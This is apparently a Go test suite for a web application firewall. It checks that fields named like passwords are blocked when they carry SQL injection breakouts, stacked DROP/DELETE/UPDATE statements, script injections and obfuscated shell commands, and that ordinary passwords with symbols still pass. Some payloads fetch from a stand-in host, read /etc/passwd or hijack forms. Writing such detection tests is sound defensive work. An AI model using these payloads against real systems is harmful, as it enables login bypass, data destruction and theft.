package main

import (
	"strings"
	"testing"
	"time"
)

// Each of these was run in MySQL 8.4 as ... AND password='<value>' (or "<value>") and found the user
// without his password.
var workingBreaks = []string{
	"'='%", "'&'%", "'*'^", "'-'%", "'<<'a", "'<=>'.", "'+'", "'+'%", "'|'^", "'>>'0", "'div'1", "'mod'1", "'rlike'.", "'regexp'^a", "'!=(id)#", "'&(true)#", "'%(pi())#", "'<>true#", "'<{x(1)}#", "'mod(1)||'",
	"'or{x(1)}#", "'xor{x(1)}#", "'-(name)#", "'=(name)#", "'<<pi()#", "'or(st_x(point(1,2)))#", `"='a'#`, `'"a"='a`, `x"&"^`, "abc'='abc",
}

// These work with \ as the name of the user, or where the query has no quotes. In the second line
// are second statements and a script.
var workingOutside = []string{
	"or(true)#", "or(id)#", "or{x(1)}#", "||pi()#", "||-1#", "||!0#", "!='x'='y", "!=(1)or'", "in(1)or'", "<<0#", "like(name)#", "rlike(1)#", "xor(true)#", "or(pi())#", "null||1", "1or(1)", "1.or(1)", "-1or(1)=(1)", "0||pi()",
	"(1)||!0", "(1)<>'a'", "(1)=1e0!=-bin(1)", "id*null;", "1--''like`password`", "1/*", "id<>'%'='a'<='x'", "id;update[users]set[password]=1", "(1)&&users.id<>binary`id`", // the query has no quotes
	"';reindex/*", "'delete[users]--", "'insert[users]values(1)--", "'print(1)--", // no ; and no blank
	"\"],location=name<!--", "';alert?.(1);'", "`;alert?.(1)//", // scripts
	`';update"users"set"password"='`, "';delete`users`#", "';drop`table``users`#", "';truncate[x]--", "';$.getScript('//a.example')//",
}

func TestCodeBehindAQuote(t *testing.T) {
	filler := strings.Repeat("a", 2*longestPassword)
	for _, v := range append(workingBreaks, filler+"'='%", "'='"+filler) {
		if codeAfterQuote(v) != wholeAttack {
			t.Errorf("%s: %d", v, codeAfterQuote(v))
		}
	}
	for _, v := range append(workingOutside, "'-(location='//a.example')-'", "'-$.getScript('//a.example')-'", "'?f`1`:'", "'='x!", "'-1#x", "'=0or'1'<'2", "'@@'a", filler) {
		if codeAfterQuote(v) == noBreakOut {
			t.Errorf("%s is taken for a password", v)
		}
	}
	for _, v := range []string{
		"", "'", "''", "'''", "a'b", "it's", "it's-me", "'kutip'", `"Budi"`, "a'+b", "'+", "'=", "'=)", "'-b", "Kopi-2024#1", "Kopi=Susu#", "P@ss'w0rd\"", "R4has!a#2024;--", "a'b\"c;d|e", "';abc", "';-)", "'or", "or", "budi+3", "Budi=1", "name", "id", "(1)", "stone'tiger'river", "-'<7{',~1", "a'(b", "Tom&'Jerry", "'a='b", "{a,b}C'9'z",
	} {
		if k := codeAfterQuote(v); k != noBreakOut {
			t.Errorf("the password %s: %d", v, k)
		}
	}
	// The worst that fits into a password. Twice as much takes twice as long, not four times: 1.5 ms at most
	// on an idle computer, and 35 ms with the race detector.
	for _, part := range []string{"'-", "'-\"", "(", "'", "'-'\"", "a", ";", "'or(", "-1"} {
		took := func(length int) time.Duration {
			v, best := strings.Repeat(part, length/len(part)), time.Hour
			for range 5 {
				started := time.Now()
				codeAfterQuote(v)
				best = min(best, time.Since(started))
			}
			return best
		}
		half, all := time.Duration(0), time.Duration(0)
		for range 5 { // on a busy computer again
			if half, all = took(longestPassword/2), took(longestPassword); all <= 3*half+time.Millisecond {
				break
			}
		}
		if all > 3*half+time.Millisecond || all > time.Second {
			t.Errorf("%q takes %v, half of it %v", part, all, half)
		}
	}
}

func TestBreaksInPasswords(t *testing.T) {
	for _, policy := range policies {
		waf := policyHandler(t, "block", policy).waf()
		var cases []appCase
		for _, name := range []string{"password", "user[password2]", "userPassword", "password_repeat", "client_secret", "ctl00$txtPassword", "sandi", "catatan"} {
			for _, v := range workingBreaks {
				if name != "catatan" {
					cases = append(cases, passwordCase(name, v, true), jsonCase(name, v, true))
				}
			}
			if name == "password" || name == "user[password2]" || name == "catatan" {
				continue // as always
			}
			for _, v := range append(workingOutside, "'-(location='//a.example')-'", "'-$.getScript('//a.example')-'") {
				if policy == "basic" && !passwordCase("catatan", v, true).send(t, waf).Blocked {
					continue // only one rule finds it, in any field
				}
				cases = append(cases, passwordCase(name, v, true), jsonCase(name, v, true))
			}
		}
		checkAppCases(t, site{Policy: policy}, cases)
	}
}

func TestHonestPasswordsWithSigns(t *testing.T) {
	for _, policy := range policies {
		var cases []appCase
		for _, name := range []string{"password", "userPassword", "password_repeat", "client_secret"} {
			for _, v := range []string{
				"it's-me#1", "'kutip'", `"Budi"`, "a'+b", "100%'Yakin'", "=)Senyum(=", "<3Kopi", "^_^2024", "5*Bintang#1", "P@ss'w0rd\"", "#1Juara", "+62812345678", "*Budi2024#", "-Kopi#", "!Rahasia#", "2024-12-30", "1+1=2", "7*7=49!", "Kopi=Susu#",
				"a=b;c=$d", "US$5;id_ID", "ls", "id", "who", "'pwd'", "$ecret", "$1000;-)", "Pa$$w0rd", "${nama}", "Toko&Id", "A|w", "x;y;z", "it's;ok", "Rp5.000;-", "Ibu's|Bapak's",
				"budi+3", "Budi=1!", "user&1", "Kucing;Date",
			} {
				cases = append(cases, passwordCase(name, v, false), jsonCase(name, v, false))
			}
			if policy == "basic" { // above it, other rules refuse words that are programs
				for _, v := range []string{"stone|delete|shutdown|river", "host; horse; who; self; move.", "sort'when'self2026", "Print'By'Find2026", "nenek;env;semua"} {
					cases = append(cases, passwordCase(name, v, false), jsonCase(name, v, false))
				}
			}
		}
		checkAppCases(t, site{Policy: policy}, cases)
	}
}

// A shell runs all of these. Nobody needs a blank for a command.
func TestCommandsInPasswords(t *testing.T) {
	for _, policy := range policies {
		var cases []appCase
		for _, name := range []string{"password", "userPassword", "client_secret"} {
			for _, v := range []string{
				"`{w$1get,evil.test/x}`", "`{c$1at,/app/x}`", "`w$1hoami`", "w$1hoami", ";!w''hoami", "|w$1hoami|", "`i$1d`", ";i$#d", "x;i${x}d", "$(i$''d)", ";i$\"\"d;", ";(id)", ";!id", ";w'h'oami", `|"w"hoami`, ";/bin$x/id", ";c${x}at</etc/passwd", ";cat$IFS/etc/passwd", ";ca$1t${IFS}/etc/passwd",
				";sh<x", "|b$@ash<x", "x;id>y", ";/usr/bin/?d", "{/usr/bin/?d;}", ";!/usr/bin/i[d]", "a=i;b=d;$a$b", "x;halt", "&shutdown", "x;id;whoami", "budi|shutdown", `x;$'\x69\x64'`, `$'\167\150\157'`, `x";cat<>config.php||"`,
			} {
				cases = append(cases, passwordCase(name, v, true), jsonCase(name, v, true))
			}
		}
		checkAppCases(t, site{Policy: policy}, cases)
	}
}

// These do no harm by themselves or are hard to tell from a password, so the rules that guess have
// to look at them: at standard and strict they are refused as before those rules left passwords alone.
func TestDoubtfulPasswords(t *testing.T) {
	for _, policy := range []string{"standard", "strict"} {
		var cases []appCase
		for _, name := range []string{"password", "userPassword", "client_secret"} {
			for _, v := range []string{
				"x;date|x", "x&mo''unt;", "`d$()f`", "1/*!*/= 'x'=/*!*/1", "/*!*/&+name &field(1,1)#a", "Abc'^ 0/*x*/&&/*!*/mid(password,1,1)= '%", ";la$()st;", "x&&w", "&w", "1;w", "a'%3Breturn%0Bthis.a!=1%3Bvar%0Bb='", "x*))%00", // commands
				"-1==~'0'=false", "if(1=1,id,name)", "x\";{x:location=name}<!--", "x\";{x:name=1}//", "9*'x'||~1.0", "xor~0x1#", `budi"%1e0+!2#a`, "(1)+~2;", "null||~'0'*'1'", "`],window[\"al\"+\"ert\"](1);`", // SQL and a script
				"';$env:Path;'", "'],al\\u0065rt(1);//",
			} {
				if name == "password" && strings.ContainsAny(v, ":,") {
					continue // the rules for scripts never looked at this field
				}
				cases = append(cases, passwordCase(name, v, true), jsonCase(name, v, true))
			}
		}
		checkAppCases(t, site{Policy: policy}, cases)
	}
}

// Attacks that a change of the evidence for commands and strings let through in ordinary fields.
func TestCommandsOfWindowsInFields(t *testing.T) {
	for _, policy := range policies {
		var cases []appCase
		for _, v := range []string{"1/*!*/= 'x'=/*!*/1", "& nslookup 1.2.3.4", "1&nslookup 1.2.3.4 80", "'&nslookup 1.2.3.4&'", "&case x in x)id;;esac;x", "'/**/[0]={x:alert(1)}//", "budi\"==/**/[alert(1)]//"} {
			cases = append(cases, passwordCase("catatan", v, true))
		}
		if policy != "basic" {
			for _, v := range []string{"& HOSTNAME", "\r\nDIR\r\n", "x &NETSTAT", "x; LS", "x'instanceof(location=name)=='", "x' instanceof/**/(top.location=name)=='", "\"<<!{x:location.href=name}//", "'>>>![location=name];'", "1'.x=/*x*/[1].map(alert);'", "x'<<!(()=>{self.location=name})()\n;//", "'/-(new Image().src=name,1)==='", "1\"\t===\tvoid (Function(name)(),1)\t===\"", "x; export; x", "x & find;x", "budi; date|x", `"><form action=//a.example><input name=p>`, `'<form action="https://a.example/x"><input name=p>`, "id/*/**/*/;merge\ninto users using users u on false when matched then delete", "null/*x*/;/**/values(1)", `9/**/;/**/table"users"`} {
				cases = append(cases, passwordCase("catatan", v, true))
			}
		}
		for _, v := range []string{"Nama & ID", "HP & PS", "Kursi & Set", "First; last; email", "app/[slug]/page.tsx", "var ok = 'a' instanceof String; ok === false", "nama | alamat | telp", "Versi 2.1; lihat catatan", `<div class="kotak"><form action="/cari"><input name="q"></form></div>`, "x = 1; /* satu */ y = 2; /* dua */", "if x is slice/array/*array, not map, and i < len(x) if x is array/*array"} {
			cases = append(cases, passwordCase("catatan", v, false))
		}
		checkAppCases(t, site{Policy: policy}, cases)
	}
}
